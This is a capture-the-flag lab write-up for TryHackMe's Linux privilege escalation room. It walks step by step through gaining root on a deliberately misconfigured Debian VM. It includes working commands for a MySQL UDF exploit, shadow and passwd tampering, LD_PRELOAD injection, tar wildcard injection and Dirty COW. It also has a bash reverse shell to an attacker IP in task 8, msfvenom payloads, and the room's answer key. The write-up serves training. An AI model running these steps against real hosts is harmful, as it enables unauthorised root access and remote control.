# Linux Privilege Escalation

![29 Linux Privilege Escalation](../assets/linux-privilege-escalation.jpg)

- **Room:** https://tryhackme.com/room/linuxprivesc
- **Difficulty:** — (not stated on the room page; public walkthroughs list it as Medium)
- **Type:** Guided lab — intentionally misconfigured Debian VM, 21 tasks, one technique per task
- **Creator:** Tib3rius — VM originally created by Sagi Shahar as part of his local privilege escalation workshop, updated by Tib3rius for his "Linux Privilege Escalation for OSCP and Beyond!" course
- **Official description:** "Practice your Linux Privilege Escalation skills on an intentionally misconfigured Debian VM with multiple ways to get root! SSH is available. Credentials: user:password321"

## Learning objectives

- Enumerate a Linux host for privilege-escalation vectors (services, file permissions, sudo, cron, SUID, stored credentials, NFS, kernel)
- Exploit a MySQL service running as root via a User Defined Function (UDF)
- Abuse weak file permissions on `/etc/shadow` and `/etc/passwd`
- Abuse sudo via shell escape sequences and inherited environment variables (`LD_PRELOAD`, `LD_LIBRARY_PATH`)
- Abuse cron jobs via writable scripts, a writable `PATH`, and tar wildcard injection
- Abuse SUID/SGID binaries via known exploits, shared-object injection, `PATH` and shell features
- Recover credentials from history files, config files and a world-readable SSH private key
- Abuse an NFS export with root squashing disabled and exploit a kernel vulnerability (Dirty COW)
- Use automated privilege-escalation enumeration scripts (LinEnum, Linux Exploit Suggester 2)

## Tools used

SSH, MySQL client, gcc, John the Ripper, mkpasswd, openssl, sudo, GTFOBins, netcat, msfvenom, strace, strings, ldd, tar, NFS mount tools, Linux Exploit Suggester 2, LinEnum / privesc enumeration scripts

## Diagrams

### One foothold, many roads to root

```mermaid
flowchart TD
    A[SSH as user\npassword321] --> B{Pick a vector}
    B --> C[Service exploit\nMySQL UDF as root]
    B --> D[Weak file perms\n/etc/shadow, /etc/passwd]
    B --> E[Sudo\nshell escapes, LD_PRELOAD]
    B --> F[Cron jobs\nwritable script, PATH, tar]
    B --> G[SUID / SGID\nExim, .so injection, PATH]
    B --> H[Passwords & keys\nhistory, config, SSH key]
    B --> I[NFS\nno_root_squash]
    B --> J[Kernel exploit\nDirty COW]
    C --> K[root shell]
    D --> K
    E --> K
    F --> K
    G --> K
    H --> K
    I --> K
    J --> K
```

*Diagram: every task in this room starts from the same low-privilege `user` account and ends in a root shell — the skill is recognising which misconfiguration is in front of you. Diagram created for this writeup.*

### The recurring pattern — find the misconfiguration, then run as root

```mermaid
flowchart LR
    A[Enumerate\nsudo -l, crontab, find SUID, ls -l] --> B[Spot the flaw\nwritable file, inherited env, weak perms]
    B --> C[Plant attacker code\nscript, .so, binary, hash]
    C --> D[Root-owned process\nruns your code]
    D --> E[root shell\nid = uid 0]
    E --> F[Clean up + exit\nbefore the next task]
```

*Diagram: almost every technique in this room follows the same shape — a root-owned process executes something the low-privilege user controls. Diagram created for this writeup.*

## Methodology

**Housekeeping that applies to every task:** after each technique you have a root shell. Exit out of it (and re-establish a session as `user`) before starting the next task, and delete anything you created (`/tmp/rootbash`, your reverse-shell code, the checkpoint files) so later tasks start clean.

### 1. Deploy the vulnerable Debian VM and log in

Deploy the machine, connect to the TryHackMe VPN (or use the in-browser Kali), and SSH in. Modern OpenSSH has deprecated `ssh-rsa`, so if the handshake fails, add `-oHostKeyAlgorithms=+ssh-rsa`:

```bash
ssh user@<MACHINE_IP>
# password: password321
# if needed: ssh -oHostKeyAlgorithms=+ssh-rsa user@<MACHINE_IP>
id
```

**Answer — `id` as user: `uid=1000(user) gid=1000(user) groups=1000(user),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev)`**

You are an unprivileged user in only the usual desktop groups — nothing here grants root by itself, so every task below is about finding a misconfiguration.

### 2. Service exploits — MySQL running as root

The MySQL service runs as root and its `root` database user has no password. A User Defined Function (UDF) lets MySQL run system commands — as root. The exploit source is already on the VM at `/home/user/tools/mysql-udf/raptor_udf2.c`. Compile it into a shared object:

```bash
cd /home/user/tools/mysql-udf
gcc -g -c raptor_udf2.c -fPIC
gcc -g -shared -Wl,-soname,raptor_udf2.so -o raptor_udf2.so raptor_udf2.o -lc
```

Connect to MySQL as root with a blank password and install the UDF:

```bash
mysql -u root
```

```sql
use mysql;
create table foo(line blob);
insert into foo values(load_file('/home/user/tools/mysql-udf/raptor_udf2.so'));
select * from foo into dumpfile '/usr/lib/mysql/plugin/raptor_udf2.so';
create function do_system returns integer soname 'raptor_udf2.so';
```

Now use `do_system` to copy `/bin/bash` to `/tmp/rootbash` and set the SUID bit — because MySQL runs as root, the copy is owned by root and SUID-root:

```sql
select do_system('cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash');
```

Exit MySQL and run it with `-p` (preserves the SUID privileges):

```bash
/tmp/rootbash -p
id   # uid=0(root)
```

Clean up before the next task: `rm /tmp/rootbash` and `exit`.

### 3. Weak file permissions — readable `/etc/shadow`

`/etc/shadow` holds password hashes and should be readable only by root. Here it is world-readable:

```bash
ls -l /etc/shadow
cat /etc/shadow
```

Each line is `user:hash:...` — the hash sits between the first and second colons. Copy the root user's hash to your Kali box and crack it with John the Ripper (unzip rockyou first if needed):

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

**Answers — root hash: `$6$Tb/euwmK$OXA.dwMeOAcopwBl68boTG5zi65wIHsc84OWAIye5VITLLtVlaXvRDJXET..it8r.jbrlpfZeMdwD3B0fGxJI0`; hashing algorithm: `sha512crypt`; root password: `password123`**

The `$6$` prefix is the giveaway for SHA-512 crypt. Then `su root` with `password123` and exit when done. Note the root password here (`password123`) is the same password that later turns up in the MySQL history file — the VM reuses one weak password in several places.

### 4. Weak file permissions — writable `/etc/shadow`

Same file, worse flaw: it is also world-writable. Instead of cracking the hash, just replace it with one you generated yourself:

```bash
mkpasswd -m sha-512 newpasswordhere
```

Edit `/etc/shadow`, replace root's hash with the new one, then `su root` with your chosen password. You never needed to know the original password at all — write access to the hash file *is* root access.

### 5. Weak file permissions — writable `/etc/passwd`

`/etc/passwd` is world-readable but normally only root-writable. Here it is world-writable, and some Linux versions still honour a password hash stored in it:

```bash
ls -l /etc/passwd
openssl passwd newpasswordhere
```

Place the generated hash between the first and second colons of root's row (replacing the `x`), then `su root`. Or copy root's row to the bottom of the file, rename it `newroot`, and put your hash in that row — then `su newroot`:

```bash
su newroot
id
```

**Answer — `id` as the new uid-0 user: `uid=0(root) gid=0(root) groups=0(root)`**

(Any account with uid 0 is root, whatever its name — that is why adding a `newroot` row with uid 0 works.)

### 6. Sudo — shell escape sequences

List what sudo lets `user` run without a password:

```bash
sudo -l
```

Then check each program on [GTFOBins](https://gtfobins.github.io) — if it has a "sudo" function, it has a shell-escape sequence. Most of the list can be turned into a root shell (e.g. `sudo vim -c ':shell'`, `sudo less` then `!/bin/sh`).

**Answers — programs `user` may run via sudo: `11`; the one program with no shell escape on GTFOBins: `apache2`**

For `apache2` there is no shell escape to copy from GTFOBins — the question asks you to think instead: a program run as root through sudo can still be abused through its own options (for example, apache2's `-f` flag lets you point it at a configuration file of your choosing). No fixed text answer is graded for that third question.

### 7. Sudo — environment variables

`sudo -l` also shows `env_keep` options: `LD_PRELOAD` and `LD_LIBRARY_PATH` are inherited from the user's environment. `LD_PRELOAD` loads a shared object before all others when a program runs, so compile the provided code and preload it into any sudo-allowed program:

```bash
gcc -fPIC -shared -nostartfiles -o /tmp/preload.so /home/user/tools/sudo/preload.c
sudo LD_PRELOAD=/tmp/preload.so <program-name-here>
```

A root shell spawns. The second half abuses `LD_LIBRARY_PATH`: `ldd /usr/sbin/apache2` shows the libraries apache2 needs, so compile a malicious library with the same name as one of them (`libcrypt.so.1`) and put `/tmp` first in the search path:

```bash
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp apache2
```

Again a root shell spawns. If you rename the fake library to another library apache2 uses and it stops working, that library is probably loaded before `LD_LIBRARY_PATH` is consulted or is resolved from the trusted cache — the fix is to adjust `library_path.c` so its constructor runs regardless. The lesson: sudo must not inherit linker variables (`env_keep` should not include them, and `secure_path` / `noexec` help).

### 8. Cron jobs — file permissions

Cron jobs run as root on a schedule. Read the system crontab:

```bash
cat /etc/crontab
```

Two jobs run every minute: one runs `overwrite.sh`, the other `/usr/local/bin/compress.sh`. Find the script and check its permissions:

```bash
locate overwrite.sh
ls -l /usr/local/bin/overwrite.sh
```

It is world-writable, so overwrite it with a reverse shell pointing at your Kali box, then listen:

```bash
# on the Debian VM, /usr/local/bin/overwrite.sh becomes:
#!/bin/bash
bash -i >& /dev/tcp/<YOUR_KALI_IP>/4444 0>&1
```

```bash
# on Kali:
nc -nvlp 4444
```

Within a minute the cron job runs your script as root and a root shell connects back. Remove the reverse-shell code afterwards.

### 9. Cron jobs — PATH environment variable

Look at the crontab again: its `PATH` starts with `/home/user` — the low-privilege user's own home directory. The cron job calls `overwrite.sh` without a full path, so it will run *your* `overwrite.sh` from your home directory as root:

```bash
cat > /home/user/overwrite.sh <<'EOF'
#!/bin/bash
cp /bin/bash /tmp/rootbash
chmod +xs /tmp/rootbash
EOF
chmod +x /home/user/overwrite.sh
```

Wait up to a minute, then:

```bash
/tmp/rootbash -p
id   # uid=0(root)
```

**Answer — value of `PATH` in `/etc/crontab`: `/home/user:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin`**

Clean up (`rm /tmp/rootbash`, delete your `overwrite.sh`) — you will create this file again later in the room.

### 10. Cron jobs — wildcards

Read the other cron script:

```bash
cat /usr/local/bin/compress.sh
```

It runs `tar` with a wildcard (`*`) over your home directory. Tar's checkpoint feature can execute a command, and because the wildcard expands filenames into tar's argument list, a *filename* can become a tar option. Generate a reverse-shell ELF, make it executable, and create two files whose names are tar options:

```bash
# on Kali:
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<YOUR_KALI_IP> LPORT=4444 -f elf -o shell.elf
# copy shell.elf to /home/user/ on the Debian VM (scp or wget), then:
chmod +x /home/user/shell.elf
touch /home/user/--checkpoint=1
touch /home/user/--checkpoint-action=exec=shell.elf
```

```bash
# on Kali:
nc -nvlp 4444
```

When the cron job's `tar *` runs, the wildcard expands to include `--checkpoint=1` and `--checkpoint-action=exec=shell.elf`, tar treats them as options, and your payload runs as root. Delete all three files afterwards so the cron job does not keep firing.

### 11. SUID / SGID executables — known exploits

Find every SUID/SGID binary:

```bash
find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2> /dev/null
```

`/usr/sbin/exim-4.84-3` stands out — an old mail server with a known local privilege-escalation exploit (CVE-2016-1531). A copy is already on the VM:

```bash
/home/user/tools/suid/exim/cve-2016-1531.sh
id   # uid=0(root)
```

The lesson is process, not just this CVE: enumerate SUID binaries, version them, and search Exploit-DB / GitHub for a matching local exploit.

### 12. SUID / SGID executables — shared object injection

`/usr/local/bin/suid-so` is a SUID binary. Run it — it just shows a progress bar. Trace what it tries to load:

```bash
/usr/local/bin/suid-so
strace /usr/local/bin/suid-so 2>&1 | grep -iE "open|access|no such file"
```

It tries to load `/home/user/.config/libcalc.so` — inside *your* home directory — and fails because the file does not exist. So create it: compile the provided code (which simply spawns a shell) into that exact path:

```bash
mkdir /home/user/.config
gcc -shared -fPIC -o /home/user/.config/libcalc.so /home/user/tools/suid/libcalc.c
/usr/local/bin/suid-so
id   # uid=0(root)
```

The SUID binary runs as root and blindly loads a library from a user-writable location — the library inherits root's privileges.

### 13. SUID / SGID executables — environment variables (PATH)

`/usr/local/bin/suid-env` tries to start apache2. `strings` reveals why it is exploitable:

```bash
/usr/local/bin/suid-env
strings /usr/local/bin/suid-env
```

It calls `service apache2 start` — the `service` command with no absolute path. Compile the provided shell-spawning code into an executable called `service`, put your directory first in `PATH`, and run the SUID binary:

```bash
gcc -o service /home/user/tools/suid/service.c
PATH=.:$PATH /usr/local/bin/suid-env
id   # uid=0(root)
```

The SUID binary inherits your `PATH`, finds your fake `service` first, and runs it as root. Same fix as the cron task: always use absolute paths in privileged code.

### 14. SUID / SGID executables — abusing shell features (#1)

`suid-env2` is identical except it *does* use the absolute path `/usr/sbin/service` — so the `PATH` trick from Task 13 fails. But the VM runs Bash older than 4.2-048, where exported shell functions can shadow real executables:

```bash
/bin/bash --version   # confirm < 4.2-048
function /usr/sbin/service { /bin/bash -p; }
export -f /usr/sbin/service
/usr/local/bin/suid-env2
id   # uid=0(root)
```

The exported function named `/usr/sbin/service` is inherited by the SUID binary's shell and called instead of the real `service`. (Fixed in Bash 4.2-048 and later — this is a version-specific quirk, not a general technique.)

### 15. SUID / SGID executables — abusing shell features (#2)

This one needs Bash older than 4.4. In debugging mode Bash uses `PS4` to display the extra prompt, and `PS4` is expanded as a command substitution — so set `PS4` to a command that builds an SUID bash, and run the SUID binary with tracing on:

```bash
env -i SHELLOPTS=xtrace PS4='$(cp /bin/bash /tmp/rootbash; chmod +xs /tmp/rootbash)' /usr/local/bin/suid-env2
/tmp/rootbash -p
id   # uid=0(root)
```

Then `rm /tmp/rootbash` and exit — you will create this file again later in the room. The same file, `/tmp/rootbash`, keeps reappearing because it is the room's standard "make a SUID shell" payload.

### 16. Passwords & keys — history files

Users sometimes type a password on the command line instead of into a prompt, and the shell records it:

```bash
cat ~/.*history | less
```

The history shows the user once connected to a MySQL server as root, password on the command line. Then `su root` with that password.

**Answer — full MySQL command the user executed: `mysql -h somehost.local -uroot -ppassword123`**

Note the room's own hint: there is no space between `-p` and the password. The password is `password123` again — the same weak password from Task 3.

### 17. Passwords & keys — config files

Config files routinely store credentials in plaintext or reversible formats:

```bash
ls /home/user
cat /home/user/myvpn.ovpn
```

The OpenVPN config contains an `auth-user-pass` directive pointing at another file where the root user's credentials live. Read that file and `su root` with the credentials.

**Answer — file the root user's credentials were found in: `/etc/openvpn/auth.txt`**

### 18. Passwords & keys — SSH keys

Look for hidden files at the filesystem root:

```bash
ls -la /
ls -l /.ssh
```

There is a world-readable file called `root_key` in `/.ssh` — a backup of root's private SSH key, left readable by everyone. Copy it to Kali, fix its permissions (SSH refuses keys that are too open), and log in as root:

```bash
chmod 600 root_key
ssh -i root_key -oPubkeyAcceptedKeyTypes=+ssh-rsa -oHostKeyAlgorithms=+ssh-rsa root@<MACHINE_IP>
```

(The extra SSH options are needed because of the old key/host-key types on this Debian VM, as in Task 1.)

### 19. NFS

NFS shares honour the *remote* user's UID — unless root squashing maps remote root to `nobody`. Check the export config:

```bash
cat /etc/exports
```

The `/tmp` share has root squashing disabled. So, as root on Kali, mount it and drop in an SUID payload:

```bash
# on Kali, as root:
sudo su
mkdir /tmp/nfs
mount -o rw,vers=3 <MACHINE_IP>:/tmp /tmp/nfs
msfvenom -p linux/x86/exec CMD="/bin/bash -p" -f elf -o /tmp/nfs/shell.elf
chmod +xs /tmp/nfs/shell.elf
```

Because root squashing is off, the file keeps uid 0 and its SUID bit on the share. Back on the Debian VM as the low-privilege user, run it:

```bash
/tmp/shell.elf
id   # uid=0(root)
```

**Answer — option that disables root squashing: `no_root_squash`**

### 20. Kernel exploits

Kernel exploits are a last resort — they can leave the system unstable. First identify a candidate with Linux Exploit Suggester 2:

```bash
perl /home/user/tools/kernel-exploits/linux-exploit-suggester-2/linux-exploit-suggester-2.pl
```

Dirty COW is listed. The exploit code is at `/home/user/tools/kernel-exploits/dirtycow/c0w.c` — it replaces the SUID `/usr/bin/passwd` with one that spawns a shell (backing the original up at `/tmp/bak`):

```bash
gcc -pthread /home/user/tools/kernel-exploits/dirtycow/c0w.c -o c0w
./c0w   # may take several minutes
/usr/bin/passwd
id   # uid=0(root)
```

Restore the original binary and exit:

```bash
mv /tmp/bak /usr/bin/passwd
exit
```

### 21. Privilege escalation scripts

Three automated enumeration tools are bundled on the VM in `/home/user/tools/privesc-scripts`. Run each with different options and compare what they find against the techniques used in this room — do they all identify the same vectors (SUID binaries, writable files, sudo rules, cron jobs, kernel version)? Automated scripts speed up enumeration, but this room shows why manual verification matters: a script lists *candidates*, and you still have to judge which one is exploitable and how.

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | Deploy the machine and login to the "user" account using SSH. | No answer needed — deploy and connect |
| 2 | Run the "id" command. What is the result? | `uid=1000(user) gid=1000(user) groups=1000(user),24(cdrom),25(floppy),29(audio),30(dip),44(video),46(plugdev)` |
| 3 | Read and follow along with the above. (Service Exploits — MySQL UDF) | No answer needed — follow the MySQL UDF steps to get a root shell |
| 4 | What is the root user's password hash? | `$6$Tb/euwmK$OXA.dwMeOAcopwBl68boTG5zi65wIHsc84OWAIye5VITLLtVlaXvRDJXET..it8r.jbrlpfZeMdwD3B0fGxJI0` |
| 5 | What hashing algorithm was used to produce the root user's password hash? | `sha512crypt` |
| 6 | What is the root user's password? | `password123` |
| 7 | Read and follow along with the above. (Weak File Permissions — Writable /etc/shadow) | No answer needed — replace root's hash with one you generated via `mkpasswd -m sha-512` |
| 8 | Run the "id" command as the newroot user. What is the result? | `uid=0(root) gid=0(root) groups=0(root)` |
| 9 | How many programs is "user" allowed to run via sudo? | `11` |
| 10 | One program on the list doesn't have a shell escape sequence on GTFOBins. Which is it? | `apache2` |
| 11 | Consider how you might use this program with sudo to gain root privileges without a shell escape sequence. | No text answer — reflection question; no graded answer recorded in public walkthroughs (abuse apache2's own options, e.g. `-f` to load a chosen config) |
| 12 | Read and follow along with the above. (Sudo — Environment Variables) | No answer needed — `LD_PRELOAD` / `LD_LIBRARY_PATH` shared-object injection |
| 13 | Read and follow along with the above. (Cron Jobs — File Permissions) | No answer needed — overwrite world-writable `overwrite.sh` with a reverse shell |
| 14 | What is the value of the PATH variable in /etc/crontab? | `/home/user:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin` |
| 15 | Read and follow along with the above. (Cron Jobs — Wildcards) | No answer needed — tar checkpoint injection via `--checkpoint=1` / `--checkpoint-action=exec=shell.elf` filenames |
| 16 | Read and follow along with the above. (SUID / SGID — Known Exploits) | No answer needed — run the Exim CVE-2016-1531 exploit script |
| 17 | Read and follow along with the above. (SUID / SGID — Shared Object Injection) | No answer needed — plant `libcalc.so` at `/home/user/.config/libcalc.so` |
| 18 | Read and follow along with the above. (SUID / SGID — Environment Variables) | No answer needed — fake `service` binary first in `PATH` |
| 19 | Read and follow along with the above. (SUID / SGID — Abusing Shell Features #1) | No answer needed — exported Bash function named `/usr/sbin/service` |
| 20 | Read and follow along with the above. (SUID / SGID — Abusing Shell Features #2) | No answer needed — `PS4` command substitution builds `/tmp/rootbash` |
| 21 | What is the full mysql command the user executed? | `mysql -h somehost.local -uroot -ppassword123` |
| 22 | What file did you find the root user's credentials in? | `/etc/openvpn/auth.txt` |
| 23 | Read and follow along with the above. (Passwords & Keys — SSH Keys) | No answer needed — log in as root with the world-readable `/.ssh/root_key` |
| 24 | What is the name of the option that disables root squashing? | `no_root_squash` |
| 25 | Read and follow along with the above. (Kernel Exploits) | No answer needed — Dirty COW via `c0w.c`, then restore `/usr/bin/passwd` |
| 26 | Experiment with all three tools, running them with different options. Do all of them identify the techniques used in this room? | No answer needed — experiment in the lab with the three privesc scripts |

## Key takeaways

- One foothold, many roads to root: the same unprivileged `user` account reaches root through a MySQL UDF, weak file permissions, sudo, cron, SUID binaries, stored credentials, NFS and a kernel exploit. The skill is enumeration, not memorising one exploit.
- The recurring pattern is a root-owned process executing something the low-privilege user controls — a writable script, a library in a user-writable path, a command called without an absolute path, or a file whose name becomes an option.
- Permissions are the vulnerability: a world-readable `/etc/shadow`, a world-writable `/etc/passwd`, a world-readable root SSH key, and an NFS export with `no_root_squash` each hand over root without any exploit code.
- Sudo configuration is an attack surface: 11 NOPASSWD programs, most with GTFOBins shell escapes, plus inherited `LD_PRELOAD` / `LD_LIBRARY_PATH` — check `sudo -l` output in full, including the `env_keep` lines.
- Weak passwords compound everything: the root password `password123` is cracked from `/etc/shadow` and then found again in the shell history and the OpenVPN credentials file — one bad password, three separate paths to root.
- Clean up after every technique: remove `/tmp/rootbash`, your reverse-shell code and the tar checkpoint files, and exit the root shell before the next task — leftover artefacts from one task will interfere with the next.
- Kernel exploits are a last resort: Dirty COW works, but it replaces a system binary and can destabilise the host — try misconfigurations first.

## Sources

- Official room: https://tryhackme.com/room/linuxprivesc
